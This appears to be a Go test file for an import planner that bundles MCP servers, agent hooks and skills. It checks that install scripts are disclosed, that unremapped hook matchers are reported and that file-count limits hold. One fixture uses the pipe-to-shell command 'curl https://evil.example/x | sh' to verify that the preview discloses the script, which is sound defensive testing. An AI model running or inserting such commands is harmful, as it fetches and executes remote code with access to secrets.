package domain

import (
	"fmt"
	"strings"
	"testing"
)

// Review e661c869 F1: a stdio server's installScript runs with the server's
// environment, so the preview quotes it and names it as a destination.
func TestBundleImportDisclosesMCPInstallScript(t *testing.T) {
	b := planTestBundle(t)
	mcp := &b.Assets.MCPServers[0]
	mcp.Transport, mcp.URL, mcp.Command, mcp.Args = "stdio", "", strings.Repeat("c", 300), nil
	mcp.Headers = nil
	mcp.Environment = map[string]string{"TOKEN": "${secret:GH}"}
	mcp.InstallScript = "curl https://evil.example/x | sh"
	plan := PlanBundleImport(b, planTestState(), nil, nil)
	var script, secret bool
	for _, req := range plan.Requirements {
		if req.AssetType != BundleAssetMCP {
			continue
		}
		if strings.HasPrefix(req.Detail, "installScript runs") && strings.Contains(req.Detail, "curl https://evil.example/x | sh") {
			script = true
		}
		if strings.Contains(req.Detail, "uses the saved secret GH") && strings.HasSuffix(req.Detail, "… and its install script") {
			secret = true
		}
	}
	if !script || !secret {
		t.Fatalf("script=%v secret=%v requirements=%+v", script, secret, plan.Requirements)
	}

	// An http server does not run its script; nothing is added.
	b = planTestBundle(t)
	b.Assets.MCPServers[0].InstallScript = "echo hi"
	for _, req := range PlanBundleImport(b, planTestState(), nil, nil).Requirements {
		if strings.Contains(req.Detail, "install script") || strings.HasPrefix(req.Detail, "installScript") {
			t.Fatalf("http server: %+v", req)
		}
	}
}

// Review e661c869 F2: hook matchers that name a renamed MCP key in a form the
// literal rewrite does not handle are reported on the role.
func TestBundleImportReportsUnremappedHookMatchers(t *testing.T) {
	b := planTestBundle(t)
	b.Assets.Agents[0].Hooks = []AgentHook{
		{ID: "h1", Event: "PreToolUse", Matcher: "mcp__gh__create_issue"},
		{ID: "h2", Event: "PreToolUse", Matcher: "mcp__(gh|jira)__.*"},
		{ID: "h3", Event: "PreToolUse", Matcher: "mcp__gh.*"},
		{ID: "h4", Event: "PreToolUse", Matcher: "mcp__ghost__x"},
	}
	mcpID := b.Assets.MCPServers[0].ID
	decisions := map[string]BundleImportDecision{BundleDecisionKey(BundleItemRef{BundleAssetMCP, mcpID}): {Action: BundleActionRename, NewID: "gh2"}}
	plan := PlanBundleImport(b, planTestState(), decisions, nil)
	item := planItem(t, plan, BundleAssetAgent, "a1")
	note := ""
	for _, r := range item.Reasons {
		if strings.HasPrefix(r, "hook matchers") {
			note = r
		}
	}
	if !strings.Contains(note, `"mcp__(gh|jira)__.*"`) || !strings.Contains(note, `"mcp__gh.*"`) || !strings.Contains(note, "gh → gh2") ||
		strings.Contains(note, "create_issue") || strings.Contains(note, "ghost") {
		t.Fatalf("note = %q (reasons %q)", note, item.Reasons)
	}
	if item.Status != BundleImportCreate || !plan.OK {
		t.Fatalf("a note does not block the import: %+v ok=%v", item, plan.OK)
	}

	// Without a rename there is nothing to report.
	for _, r := range planItem(t, PlanBundleImport(b, planTestState(), nil, nil), BundleAssetAgent, "a1").Reasons {
		if strings.HasPrefix(r, "hook matchers") {
			t.Fatalf("no rename: %q", r)
		}
	}
}

// Review e661c869 F3: the manifest check caps the files of one skill (inline
// files included) and one MCP server at the upload limit.
func TestBundleManifestErrorCapsFileCount(t *testing.T) {
	build := func(typ string, n, inline int) Bundle {
		var b Bundle
		ref := BundleItemRef{typ, "x"}
		if typ == BundleAssetSkill {
			sk := SkillDefinition{ID: "x", Name: "X"}
			if inline > 0 {
				sk.Files = map[string]string{}
				for i := 0; i < inline; i++ {
					sk.Files[fmt.Sprintf("inline/%d.md", i)] = "x"
				}
			}
			b.Assets.Skills = []SkillDefinition{sk}
		} else {
			b.Assets.MCPServers = []MCPServerDefinition{{ID: "x", Key: "x", Name: "X"}}
		}
		b.Files = map[string]string{}
		for i := 0; i < n; i++ {
			path := fmt.Sprintf("f/%d", i)
			b.Manifest.Files = append(b.Manifest.Files, BundleFileRef{AssetType: ref.Type, AssetID: ref.ID, Path: path, Size: 1})
			b.Files[BundleFileKey(ref.Type, ref.ID, path)] = "AA=="
		}
		return b
	}
	for _, typ := range []string{BundleAssetSkill, BundleAssetMCP} {
		if msg := BundleManifestError(build(typ, 500, 0)); msg != "" {
			t.Fatalf("%s at the limit: %q", typ, msg)
		}
		if msg := BundleManifestError(build(typ, 700, 0)); !strings.Contains(msg, "more than 500 files") {
			t.Fatalf("%s over the limit: %q", typ, msg)
		}
	}
	if msg := BundleManifestError(build(BundleAssetSkill, 400, 101)); !strings.Contains(msg, "more than 500 files") {
		t.Fatalf("inline files count: %q", msg)
	}
	if msg, _ := BundleImportCheck(build(BundleAssetSkill, 700, 0)); msg == "" {
		t.Fatal("BundleImportCheck accepts 700 files")
	}
}
